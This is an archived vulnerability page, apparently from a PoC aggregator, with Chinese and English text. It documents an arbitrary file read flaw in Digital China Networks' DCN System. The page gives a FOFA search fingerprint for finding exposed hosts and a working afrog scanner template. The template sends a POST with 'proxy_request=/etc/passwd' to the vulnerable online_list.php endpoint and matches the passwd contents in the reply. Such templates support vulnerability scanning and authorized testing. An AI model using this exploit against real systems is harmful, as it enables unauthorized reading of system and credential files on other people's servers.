---
title: 'dcn-online-list-fileread: DCN System Online_list.php Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: DCN System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dcn-online-list-fileread.yaml
biupoc_url: https://poc.biu.life/ti/oRgUHJf4jbaDvIvshuu_aRQ0dwAvDz-8dTqeOcJtmDxYgiXkjkXV_Lb5ZArsMkAwOlOJTTyeze7eVzUMUL-XLd6QyuNWJgfsBWyNvMlQyS0CKnLsXVvRZJg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/DCN/%E7%A5%9E%E5%B7%9E%E6%95%B0%E7%A0%81DCN%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3online_list.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/l1593572468/article/details/138914709
- https://www.secevery.com/toBugInfo?id=1868973134038482945
- https://gitea.com/Run0nceEx/POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# dcn-online-list-fileread: DCN System Online_list.php Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oRgUHJf4jbaDvIvshuu_aRQ0dwAvDz-8dTqeOcJtmDxYgiXkjkXV_Lb5ZArsMkAwOlOJTTyeze7eVzUMUL-XLd6QyuNWJgfsBWyNvMlQyS0CKnLsXVvRZJg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DCN System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Digital China Networks (DCN) System online_list.php interface has an arbitrary file read vulnerability.An attacker can read arbitrary files by sending a specially crafted POST request.FOFA: body="style/blue/css/dcn_ui.css"

## PoC

```yaml
id: dcn-online-list-fileread
info:
  name: DCN System Online_list.php Arbitrary File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Digital China Networks (DCN) System online_list.php interface has an arbitrary file read vulnerability.
    An attacker can read arbitrary files by sending a specially crafted POST request.
    FOFA: body="style/blue/css/dcn_ui.css"
  reference:
    - https://github.com/wy876/POC/blob/main/DCN/%E7%A5%9E%E5%B7%9E%E6%95%B0%E7%A0%81DCN%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3online_list.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: dcn,lfi,fileread
  created: 2024/12/30

rules:
  r0:
    request:
      method: POST
      path: /function/auth/user/online_list.php
      body: proxy_request=/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_dcn-online-list-fileread-dcn-system-online-list-php-arbitrary-file-read.yaml`](../../pocs/2025/2025_dcn-online-list-fileread-dcn-system-online-list-php-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dcn-online-list-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/DCN/%E7%A5%9E%E5%B7%9E%E6%95%B0%E7%A0%81DCN%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3online_list.php%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/l1593572468/article/details/138914709
- https://www.secevery.com/toBugInfo?id=1868973134038482945
- https://gitea.com/Run0nceEx/POC
- https://zhuanlan.zhihu.com/p/1932214870562047555
